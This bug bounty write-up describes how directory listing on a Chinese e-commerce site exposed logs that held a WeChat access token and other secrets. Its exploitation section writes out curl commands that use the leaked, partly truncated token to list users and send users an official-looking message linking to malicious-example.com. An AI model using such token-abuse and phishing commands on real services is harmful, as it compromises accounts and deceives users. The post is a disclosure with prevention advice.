# Directory Listing

- **Source URL:** https://medium.com/@duncanochieng682/directory-listing-how-a-simple-misconfiguration-exposed-an-applications-wechat-access-tokens-and-4b3e45328d44?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20251128175936/https://medium.com/@duncanochieng682/directory-listing-how-a-simple-misconfiguration-exposed-an-applications-wechat-access-tokens-and-4b3e45328d44
- **Fetched:** 2026-12-19
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/11819 (id 11819)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# **Directory Listing: How a simple misconfiguration exposed an Application’s Wechat access tokens and more**

Hello, world! It’s been a while. Not about to make that any longer. In that case, let’s get right to it.

Once upon a time in the wild, I came across a Chinese-based application at `abc.target.cn` that, according to Google Translate, appeared to be an e-commerce store/company.

Not to bore you with details that have nothing to do with the bug itself, I’ll jump straight in. As usual, I started with Wappalyzer for instant profiling. This revealed a .NET framework application, suggesting a Windows server running IIS despite the fact that there’s Nginx as well.

Why focus on the web server? Right. As a young pentester in the wild, if you’re lucky enough, you’ll find a “senior” who shares their tricks. “When you see this port open, run this script.” You run the script and, yaay, there are the crown jewels. But as much adrenaline as that triggers, it’s never enough, at least, for me: In a world so focused on HOW to solve X, always be the one who cares about the “WHY?”.

Different servers, different configurations. Most people toggle features they don’t fully understand. In web server configuration, there’s a setting that, when enabled, allows web directories to be browsed like a regular file system. It’s called directory listing.

The application in question had this misconfiguration. Using content discovery tools, I identified a suspicious directory called `system`. Why would an ecommerce app have a web-accessible `/system` directory? I opened `https://abc.target.cn/system` in my browser.

Was this “intended behavior”? You must always verify this before getting too excited. The directory listing revealed subdirectories with names suggesting what they stored and these looked like log directories. The `weixin, and debug`subdirectory immediately caught my attention! Weixin, internationally known as (WeChat) is China's major messaging platform. "What if there's valuable information here?" I thought.

A review of the exposed logs revealed a concerning breadth of leaked secrets, from internal JWT tokens to credentials for multiple integrated services. To best showcase the potential for abuse, I narrowed my focus to the `weixin` and `debug` subdirectories. It was there, amidst the Chinese text, that one critical string stood out in plain ASCII: an `access_token`. This key provided the most direct path to a high-impact compromise without affecting valid user accounts.

### From Curiosity to Compromise

When you find a token, always strive to demonstrate usage. Only then will you confirm it’s actually an API key that grants authenticated access. There were a lot of secret’s exposed in the log files.

Here’s a slight tangent: API keys and access tokens are how third-party services authenticate users. Picture three bank customers using the same bank. How does the bank differentiate them? Account numbers! Some services require an extra detail like a PIN (secret). In our case, just the `access_token` was enough.

The token I found was the “account number” to this application’s WeChat identity. With some quick research and genAI help, I created proof-of-concept requests showing what this token could do.

### The Exploitation Chain

First, verified the token was valid by querying WeChat’s API:

`curl "https://api.weixin.qq.com/cgi-bin/get_current_selfmenu_info?access_token=92_uEOumys8RGcaN..."`
Success. The API responded, confirming we had a live key.

Next, I mapped the user base:

`curl "https://api.weixin.qq.com/cgi-bin/user/get?access_token=92_uEOumys8RGcaN..."`
The response revealed user IDs that could be leveraged in other attacks like phishing.

I then proceeded to see how much access the token gives us by retrieving private message templates:

`curl "https://api.weixin.qq.com/cgi-bin/template/get_all_private_template?access_token=..."`
These templates let the application send official-looking messages.

Finally, the smoking gun: sending messages to registered users as the application:

```
curl -X POST "https://api.weixin.qq.com/cgi-bin/message/template/send?access_token=92_Ke87wBuI..." \
-H "Content-Type: application/json" \
-d '{
  "touser":"oVL...................3og",
  "template_id":"yK.............i_jM.........",
  "url":"https://malicious-example.com",
  "data":{
    "first": {"value":"You have a new message","color":"#173177"},
    "keyword1": {"value":"June 6, 2025","color":"#173177"},
    "keyword2": {"value":"WeChat Notification","color":"#173177"},
    "remark": {"value":"Click to view details","color":"#173177"}
  }
}'
```
The result? A perfectly crafted, official-looking message delivered to users, with a link controlled by an attacker. Any user that receives this official-looking message from their ecommerce application, would be somehow compelled to click the link. This represents just the tip of the iceberg in terms of potential damage. But wearing the white hat of bug bounty hunters, pentester and security consultants, our mission is to onlyprove the flaw exists, not weaponize it.

### Conclusion

This wasn’t about sophisticated hacking. It was about understanding basic configurations and their consequences. The chain of failure was simple:

1. Directory listing enabled: the unlocked door
2. Sensitive data in accessible logs: the keys left on the table

How to Prevent This:

- Disable directory listing on production web servers
- Store logs securely in non-web-accessible locations
- Never write secrets to logs: tokens don’t belong in text files
- Practice least privilege: ensure components have only necessary permissions

The “senior” might say “just run the script,” but understanding the why transforms you from someone who finds bugs to someone who can also help prevent them. A single misconfigured toggle can nullify an entire security architecture so it’s really important to understand what those toggles actually do.
